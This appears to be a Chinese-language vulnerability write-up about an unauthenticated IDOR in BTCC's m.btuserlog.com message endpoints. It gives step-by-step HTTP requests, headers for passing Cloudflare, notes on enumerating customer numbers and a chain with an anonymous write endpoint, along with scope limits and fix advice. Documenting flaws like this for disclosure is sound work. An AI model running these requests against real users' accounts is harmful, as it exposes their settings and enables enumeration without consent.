# BTCC m.btuserlog.com /msg/* 无凭据按 customerNo 读他人消息中心状态

## 结论

`POST /msg/msgUnReadCount`（以及同族 `/msg/msgUnReadTotal`、`/msg/setReadBatch`）**不校验任何 token / Cookie / 登录态**，
服务端直接信任请求体里的 `customerNo` 作为用户标识，**无属主校验**：

| 接口 | 方法 | 效果 | 验证强度 |
|---|---|---|---|
| `/msg/msgUnReadCount` | POST | 按 body `customerNo` 返回该用户 10 类消息类型的推送开关 `status`（Y/N）+ 未读计数 | **实测成立**（三组对照逐字段分叉） |
| `/msg/msgUnReadTotal` | POST | 同族未读总数（同后端） | 路由/同族，未单独做对照 |
| `/msg/setReadBatch` | POST | 匿名调用返回 `code=0`（标记已读类写操作） | **写侧未对真实用户验证**，仅证明可调 |

泄露面：**通知推送开关状态与未读计数**，**不含**手机号 / 邮箱 / 消息正文。
价值不在于这几项数据本身，而在于：
- 它是 `/public/msgPush/updateMsgTypeStatus` 匿名写口的**回读通道**，二者组合成「匿名改 + 匿名读任意用户消息中心状态」的链路（见知识库 `btcc-public-msgpush-updatemsgtypestatus-collecttoken-unauth`）；
- 提供了一个「按 customerNo 取用户维度状态」的稳定 oracle，可用于确认某个 customerNumber 是否存在及是否为活跃用户。

## 前置

1. 目标 443 可达（`m.btuserlog.com` 前置 Cloudflare）。
2. **零凭据**：不需要账号、Cookie、token。
3. 需带普通浏览器客户端提示头过 Cloudflare（`sec-ch-ua` / `sec-ch-ua-mobile` / `sec-ch-ua-platform` / `Accept-Language` + 常见 UA）；
   这**只是过边缘人机校验，不是业务凭据**。未带时可能被 403 `cf-mitigated: challenge` 拦下。
4. 执行机有系统/ TUN 代理时加 `--noproxy '*'`。
5. 需要目标 `customerNo`（BTCC customerNumber，8 位数字）。验证时用**自己控制的账号**做阳性组、用自造串做阴性组。
6. 串行 ≥4s/请求。

## 复现步骤

### 0) 阴性对照（证明路由真实、参数必填）

```http
POST /msg/msgUnReadCount HTTP/2
Host: m.btuserlog.com
Content-Type: application/json

{}
```
→ `HTTP/2 200`，约 84B：
```json
{"code":"-1","msg":"param is wrong:platFormmust not be null"}
```
这是**字段绑定式报错，不是鉴权拦截** → 该接口没有登录态前置校验。

随机路径对照：
```
GET https://m.btuserlog.com/zzq7138rand → 404 / 1207B Cloudflare 404
POST https://m.btuserlog.com/msg/pushSwitchList → 404 / 120B Spring path 回显
```

### 1) 无 customerNo 基线（全量类型模板）

```http
POST /msg/msgUnReadCount HTTP/2
Host: m.btuserlog.com
sec-ch-ua: "Chromium";v="131", "Not_A Brand";v="24"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Content-Type: application/json

{"platForm":"android","appVersion":"8998","appKey":"","lang":"en","typeId":"157"}
```
→ `HTTP/2 200`，约 2474B：
```json
{"code":"0","msg":"成功","data":[{"count":0,"typeCode":"STRATEGY",...,"status":"Y"}, ... 10 条真实类型 ...],"ok":true}
```

### 2) 自造 customerNo（阴性组：不存在的用户）

```http
POST /msg/msgUnReadCount HTTP/2
Host: m.btuserlog.com
Content-Type: application/json

{"platForm":"android","appVersion":"8998","appKey":"","lang":"en","typeId":"157","customerNo":"zzq7138nx"}
```
→ `HTTP/2 200`，约 1825B；`data` = 4 条真实类型 + 6 条 `null`，status 全 `Y`。
⇒ 服务端**确实消费了该字段**（结构随值变化），自造值走"空用户模板"。

### 3) 目标 customerNo（阳性组：自控真实账号）

```http
POST /msg/msgUnReadCount HTTP/2
Host: m.btuserlog.com
Content-Type: application/json

{"platForm":"android","appVersion":"8998","appKey":"","lang":"en","typeId":"157","customerNo":"<SELF_CUSTOMER_NO>"}
```
→ `HTTP/2 200`，约 2373B；`data` = 10 条类型，其中 `NEWS` / `STRATEGY` / `PRICE` 的 `status="N"`，其余 `"Y"`。

**这条就是成立判据**：响应与该账号真实的个人推送设置逐字段吻合，且与步骤 1（无值）/步骤 2（伪造值）**明确分叉**；
全程无 Cookie/无 token ⇒ 服务端按请求体 customerNo 做了用户维度查询，**无属主校验**。

## 判据速查

| 现象 | 含义 |
|---|---|
| 200 + `{"code":"0","msg":"成功","data":[10 条 typeCode...],"ok":true}` | 读口匿名可用 |
| `{"code":"-1","msg":"param is wrong:platFormmust not be null"}` | 字段绑定报错（**不是**鉴权） |
| 真实 customerNo 与自造值/空值的 `data` 结构、status 逐字段不同 | 按 customerNo 查询成立（IDOR/未授权读） |
| 三组响应逐字节同形 | 不成立（服务端兜底成默认模板，或已加鉴权） |
| 403 + `cf-mitigated: challenge` | 缺浏览器客户端提示头，不是业务鉴权 |

## 失败 / 假阴性常见原因

1. **不带 `sec-ch-ua*` 头** → Cloudflare Managed Challenge 403，被误认为"接口没了"。
2. **只测无 customerNo 的基线就下结论** → 只能证明路由存在；必须做「无值 / 伪造值 / 真实自控值」三组对照。
3. 用代理导致头被改写或出口被挑战 → `--noproxy '*'` 复核。
4. 拿别人的 customerNo 测试 → 越界。只用自控账号或自造值。
5. 期待返回手机号/邮箱 → 本接口不含 PII，别把影响面吹成 PII 泄露。
6. 写侧 `/msg/setReadBatch` 返回 `code=0` 只说明可调用，**不等于**已对他人数据生效（需回读确证，且勿对第三方账号操作）。

## 影响与边界

- 可匿名读取任意已知 customerNo 的**推送开关状态 + 未读计数**；customerNumber 为 8 位数字，属可枚举空间（枚举本身另需考虑速率/风控）。
- 与匿名写口组合：`/public/msgPush/updateMsgTypeStatus` 改写 status → 本接口回读确认，构成完整可验证链路。
- **不**泄露手机号、邮箱、消息正文；**不**能读取通知内容（那是 `/public/msgPush/msgDetailInfo/{id}` 的另一条 IDOR，见 `btcc-mis-msgpush-msgdetailinfo-anon-idor-id-enum`）。
- `/msg/setReadBatch` 的写效果本轮按只读边界**未对真实用户验证**，结论限定为"匿名可调用、返回成功"。

## 修复建议

`/msg/*` 必须从签名 token / 会话取 customerNo，禁止采信请求体自报值；对 `setReadBatch` 等写口加属主校验与幂等审计；
对 customerNo 维度接口加登录态 + 速率限制；关闭字段绑定错误里直接回显内部字段名的行为。

## 关联条目

- `btcc-public-msgpush-updatemsgtypestatus-collecttoken-unauth`（写侧：匿名改推送开关 / 绑 FCM token，本接口是其回读 oracle）
- `btcc-mis-msgpush-msgdetailinfo-anon-idor-id-enum`（读侧：`/public/msgPush/msgDetailInfo/{id}` 读私人通知正文）